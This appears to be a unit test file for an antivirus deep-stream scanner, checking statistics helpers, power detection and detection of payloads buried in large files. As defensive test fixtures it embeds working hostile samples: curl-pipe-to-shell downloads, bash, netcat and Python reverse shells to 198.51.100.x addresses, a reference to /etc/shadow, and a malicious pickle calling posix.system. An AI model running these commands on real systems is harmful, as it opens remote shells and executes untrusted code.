# SPDX-License-Identifier: GPL-2.0-only
"""Unit tests for hearthprobe_deep_stream (Stream A, HearthProbe Deep v1)."""

from __future__ import annotations

import hashlib
import struct
import sys
import tempfile
import unittest
from pathlib import Path

REPO_ROOT = Path(__file__).resolve().parents[3]
for _sub in ("scanning", "monitoring", "audit_policy"):
    _p = str(REPO_ROOT / "HearthAV" / "src" / _sub)
    if _p not in sys.path:
        sys.path.insert(0, _p)

import hearthprobe_deep_stream as stream  # noqa: E402


def _make_minimal_elf(extra: bytes = b"") -> bytes:
    e_ident = b"\x7fELF\x02\x01\x01" + b"\x00" * 9
    ehdr = e_ident + struct.pack(
        "<HHIQQQIHHHHHH", 2, 62, 1, 0x401000, 64, 0, 0, 64, 56, 1, 64, 0, 0
    )
    phdr = struct.pack(
        "<IIQQQQQQ", 1, 5, 0, 0x400000, 0x400000, 64 + 56 + len(extra), 64 + 56 + len(extra), 0x1000
    )
    return ehdr + phdr + extra


class TestHypergeometricAndPower(unittest.TestCase):
    def test_hypergeometric_bounds_and_edges(self) -> None:
        self.assertEqual(stream.hypergeometric_hit_prob(100, 0, 10), 0.0)
        self.assertEqual(stream.hypergeometric_hit_prob(100, 10, 0), 0.0)
        self.assertEqual(stream.hypergeometric_hit_prob(0, 10, 5), 0.0)
        self.assertEqual(stream.hypergeometric_hit_prob(100, 100, 1), 1.0)
        self.assertEqual(stream.hypergeometric_hit_prob(100, 60, 41), 1.0)
        p_small = stream.hypergeometric_hit_prob(1000, 10, 10)
        p_big = stream.hypergeometric_hit_prob(1000, 100, 10)
        self.assertGreater(p_big, p_small)
        self.assertGreater(p_small, 0.0)
        self.assertLess(p_big, 1.0)

    def test_detect_power_posture_skips_device_batteries(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            # Peripheral mouse battery (should be ignored!)
            mouse = root / "hidpp_battery_0"
            mouse.mkdir()
            (mouse / "type").write_text("Battery\n", encoding="utf-8")
            (mouse / "scope").write_text("Device\n", encoding="utf-8")
            (mouse / "status").write_text("Discharging\n", encoding="utf-8")
            self.assertEqual(stream.detect_power_posture(root), "ac")

            # System battery discharging -> battery
            bat = root / "BAT0"
            bat.mkdir()
            (bat / "type").write_text("Battery\n", encoding="utf-8")
            (bat / "scope").write_text("System\n", encoding="utf-8")
            (bat / "status").write_text("Discharging\n", encoding="utf-8")
            self.assertEqual(stream.detect_power_posture(root), "battery")

            # Mains online overrides -> ac
            ac = root / "AC"
            ac.mkdir()
            (ac / "type").write_text("Mains\n", encoding="utf-8")
            (ac / "online").write_text("1\n", encoding="utf-8")
            self.assertEqual(stream.detect_power_posture(root), "ac")


class TestPeltHaarAndEDetector(unittest.TestCase):
    def test_pelt_finds_regime_shift(self) -> None:
        series = [(0.1, 0.1, 0.9, 1.0)] * 10 + [(0.9, 0.8, 0.0, 0.0)] * 4 + [(0.1, 0.1, 0.9, 1.0)] * 10
        cps, evals = stream.pelt_multivariate(series, penalty=0.08, min_seg=1)
        self.assertIn(10, cps)
        self.assertIn(14, cps)
        self.assertLess(evals, len(series) * (len(series) + 1) // 2)

    def test_haar_wavelet_scores_peak_at_transition(self) -> None:
        vals = [0.1] * 8 + [0.95] * 2 + [0.1] * 6
        scores = stream.haar_wavelet_anomaly_scores(vals)
        self.assertEqual(len(scores), len(vals))
        self.assertAlmostEqual(max(scores), 1.0, places=3)
        self.assertEqual(scores[0], min(scores))

    def test_e_detector_never_exits_on_benign_prefixes(self) -> None:
        det = stream.EDetector(threshold=20.0)
        for _ in range(1000):
            det.update(100.0, verified_malicious=False)
            self.assertFalse(det.should_exit())
        det.update(25.0, verified_malicious=True)
        self.assertTrue(det.should_exit())


class TestStreamDeepScan(unittest.TestCase):
    def test_sparse_48mib_buried_elf_detected_and_localized(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            p = Path(td) / "sparse48.bin"
            off = 36 * 1024 * 1024
            payload = _make_minimal_elf(b"curl http://198.51.100.20/s.sh | bash\n/etc/shadow\n")
            with p.open("wb") as fh:
                fh.seek(off)
                fh.write(payload)
                fh.seek(48 * 1024 * 1024 - 1)
                fh.write(b"\x00")
            res = stream.stream_deep_scan(p, power="ac", block_size=65536)
            self.assertTrue(res["detected"])
            self.assertGreaterEqual(res["coverage_ratio"], 0.99)
            self.assertLess(res["peak_py_heap_mib"], 16.0)
            self.assertTrue(res["localized_offsets"])
            err = min(abs(o - off) for o in res["localized_offsets"])
            self.assertLessEqual(err, 65536)

    def test_split_64k_boundary_anchors(self) -> None:
        cases = [
            ("elf.bin", 65536 - 2, _make_minimal_elf(b"curl http://198.51.100.51/x | sh\n")),
            ("devtcp.bin", 65536 - 4, b"bash -i >& /dev/tcp/198.51.100.52/4444 0>&1\n"),
            ("pkl.bin", 65536 - 6, b"\x80\x04cposix\nsystem\n\x8c\x11echo test.example\x85R."),
        ]
        with tempfile.TemporaryDirectory() as td:
            for fname, off, pay in cases:
                p = Path(td) / fname
                with p.open("wb") as fh:
                    fh.seek(off)
                    fh.write(pay)
                    fh.seek(2 * 65536 - 1)
                    fh.write(b"\x00")
                res = stream.stream_deep_scan(p, power="ac", block_size=65536)
                self.assertTrue(res["detected"], f"Failed split boundary {fname}")
                err = min(abs(o - off) for o in res["localized_offsets"])
                self.assertLessEqual(err, 65536)

    def test_benign_uniform_and_sparse_zero_no_fp(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            p_zero = Path(td) / "zero.bin"
            with p_zero.open("wb") as fh:
                fh.seek(16 * 1024 * 1024 - 1)
                fh.write(b"\x00")
            r_zero = stream.stream_deep_scan(p_zero, power="ac", block_size=65536)
            self.assertFalse(r_zero["detected"])

            p_uni = Path(td) / "uni.bin"
            with p_uni.open("wb") as fh:
                for i in range(16):
                    fh.write(hashlib.shake_256(f"uni-test-{i}".encode()).digest(65536))
            r_uni = stream.stream_deep_scan(p_uni, power="ac", block_size=65536)
            self.assertFalse(r_uni["detected"])


class TestBlueHardeningStreamRegressions(unittest.TestCase):
    """Regression coverage for RC-03, RC-04, and RC-05."""

    def test_rc03_rejects_symlink_and_fifo_without_blocking(self) -> None:
        import os
        import time

        with tempfile.TemporaryDirectory() as td:
            target = Path(td) / "real.sh"
            target.write_bytes(b"#!/bin/bash\nbash -i >& /dev/tcp/198.51.100.1/4444 0>&1\n")
            sym = Path(td) / "link.sh"
            sym.symlink_to(target)
            s_res = stream.stream_deep_scan(sym, power="ac")
            self.assertEqual(s_res["bytes_scanned"], 0)
            self.assertIn("file:not_regular", s_res["limits"])

            fifo = Path(td) / "pipe.fifo"
            os.mkfifo(fifo)
            t0 = time.perf_counter()
            f_res = stream.stream_deep_scan(fifo, power="ac")
            self.assertLess(time.perf_counter() - t0, 1.0)
            self.assertEqual(f_res["bytes_scanned"], 0)
            self.assertIn("file:not_regular", f_res["limits"])

    def test_rc04_anchor_priority_defeats_decoy_curl_flood(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            p = Path(td) / "flood.log"
            chunks = [
                (b"# use curl https://docs.example/item\n" + b"x" * 131000) for _ in range(20)
            ]
            chunks.append(b"mkfifo /tmp/f; cat /tmp/f | /bin/sh -i 2>&1 | nc 198.51.100.99 4444 >/tmp/f\n")
            p.write_bytes(b"".join(chunks))
            res = stream.stream_deep_scan(p, power="ac", block_size=65536)
            self.assertTrue(res["detected"])

    def test_rc05_carved_backward_window_catches_mid_script_py_revshell(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            p = Path(td) / "split.log"
            prefix = b"2026-12-27 INFO startup ok\n" * 7300
            pay = (
                b"import socket, os, subprocess\n"
                b"s = socket.socket()\n"
                b"s.connect(('198.51.100.55', 4444))\n"
                b"os.dup2(s.fileno(), 0); os.dup2(s.fileno(), 1)\n"
                b"subprocess.call(['/bin/sh', '-i'])\n"
            )
            p.write_bytes(prefix + pay + b"\n" * 1024)
            res = stream.stream_deep_scan(p, power="battery", block_size=65536)
            self.assertTrue(res["detected"])
            self.assertGreaterEqual(res["score"], 6.0)


if __name__ == "__main__":
    unittest.main()
